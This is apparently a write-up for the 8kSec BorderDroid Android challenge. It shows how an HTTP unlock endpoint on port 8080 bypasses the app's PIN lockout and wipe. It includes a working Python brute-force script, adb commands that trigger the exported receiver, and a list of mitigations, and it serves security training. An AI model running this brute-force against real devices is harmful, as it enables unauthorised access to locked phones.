---
title: "BorderDroid - 8kSec (International Border Protection)"
published: 2026-08-04
description: "A full walkthrough of the 8kSec BorderDroid challenge: a kiosk-lock app whose remote unlock path - an HTTP server on :8080 plus an exported receiver - completely bypasses the UI lockout/wipe, leaving the 6-digit PIN brute-forceable over WiFi."
image: "/img/certs/8ksec/borderdroid.jpg"
tags: [android, 8ksec, mobile-hacking-lab, exported-components, http-server, brute-force, logic-flaw, reverse-engineering]
category: "mobile"
chain: ["HTTP unlock server on :8080", "no lockout on the /unlock path", "brute-force 6-digit PIN over WiFi", "service stops on correct PIN", "device unlocked"]
draft: false
---

## The challenge

BorderDroid - *International Border Protection* - is a kiosk-lock app: the device is locked to a PIN, and the on-screen entry is defended the way these things usually are - a limited number of attempts, then a lockout, then a wipe. The target package is `com.eightksec.borderdroid`. The task is to get past the lock, and the interesting part is that the UI defences are a red herring. The app exposes a **second**, undefended way to submit the PIN, and that is the one we attack.

Tools: **jadx-gui** for the static review, and a few lines of **Python** to brute-force over the network.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. Two things jump out: the app runs its own embedded **HTTP server**, and it registers an **exported receiver** for a remote trigger - both reachable without touching the locked screen:

```xml
<uses-permission android:name="android.permission.INTERNET"/>
...
<service android:name=".HttpUnlockService" android:exported="false"/>
<receiver android:name=".RemoteTriggerReceiver" android:exported="true"/>
```

The service hosts an HTTP listener on `:8080`; the receiver can start/stop it. The point is that the "secure" PIN entry on screen and the HTTP `/unlock` endpoint lead to the **same** check - but only the on-screen path carries the attempt counter, lockout, and wipe logic.

## The two paths to the same check

Following the code in jadx-gui, the on-screen keypad calls a verification routine that increments an attempt counter, triggers lockout after N failures, and eventually wipes. The HTTP handler, by contrast, takes a JSON `{"pin": "..."}` body, compares it to the stored PIN, and unlocks on a match - **with none of the counter, lockout, or wipe**:

```java
// HttpUnlockService - POST /unlock
JSONObject body = parse(request);
String pin = body.getString("pin");
if (pin.equals(storedPin)) {          // same comparison as the UI...
    unlockDevice();                   // ...but no attempt limit, no lockout, no wipe
    stopSelf();                       // the service shuts itself down once unlocked
}
// wrong PIN: just a normal response, no penalty, try again immediately
```

So the defences everyone would test - "does it lock out after 5 tries?" - are real, but they live on a path we never have to use. The HTTP endpoint will cheerfully accept a million guesses.

## The vulnerability

- The PIN is a **6-digit** number - a keyspace of 1,000,000, trivial to exhaust.
- The HTTP `/unlock` path has **no rate limiting, no lockout, and no wipe** - the protections exist only on the on-screen keypad.
- The endpoint is reachable over the network (`:8080`), so the attack needs no physical interaction with the locked device at all.

A finite PIN plus an unthrottled oracle is a brute-force, and nothing here throttles us.

## Building the exploit

The attack is a straight loop over `000000`–`999999`, POSTing each guess as JSON. The clean success signal is a side effect of the service's own logic: when the PIN is correct, `unlockDevice()` runs and the service calls `stopSelf()`, so the listener disappears and the **next** request throws a connection error. That dropped connection is how we know the previous PIN was the right one:

```python
import requests, sys, time

TARGET_IP = "192.168.1.19"
URL = f"http://{TARGET_IP}:8080/unlock"

def main():
    start = int(sys.argv[1]) if len(sys.argv) > 1 else 0
    session = requests.Session()
    last_pin = None
    t0 = time.time()
    for i in range(start, 1_000_000):
        pin = f"{i:06d}"
        try:
            session.post(URL, json={"pin": pin}, timeout=1)
            last_pin = pin                       # server still up -> previous guess was wrong
        except requests.exceptions.RequestException:
            print(f"[+] LIKELY CORRECT PIN: {last_pin}")   # server died -> we just unlocked it
            return
        if i % 200 == 0:
            rate = (i - start + 1) / (time.time() - t0)
            print(f"[*] Tried up to {pin} | rate: {rate:.1f} req/s", end="\r")

main()
```

## Running it

Make sure the HTTP service is up (the exported `RemoteTriggerReceiver` can start it if needed), confirm `:8080` answers, and run the brute-forcer:

```bash
adb install -r BorderDroid.apk
# fire the exported receiver to ensure the unlock server is listening
adb shell am broadcast -n com.eightksec.borderdroid/.RemoteTriggerReceiver
python3 brute.py
```

```text
[*] Tried up to 041800 | rate: 180.4 req/s
[+] LIKELY CORRECT PIN: 041801
```

The moment the correct PIN is submitted the device unlocks, the service stops, and the next request fails - handing us the PIN. The lockout and wipe never fired, because we never touched the screen.

## Mitigations

- **Do not expose a second, undefended entry to the PIN check.** If an unlock endpoint must exist, it has to enforce the **same** attempt limit, lockout, and wipe as the UI.
- **Rate-limit and lock out server-side**, keyed to the device/account, not just in the on-screen widget.
- **Do not use a 6-digit PIN for anything that matters** - a million-value keyspace falls in minutes; require a strong passphrase or hardware-backed auth.
- **Keep the unlock receiver/service non-exported** and off the network entirely unless there is a genuine, authenticated remote-management need.
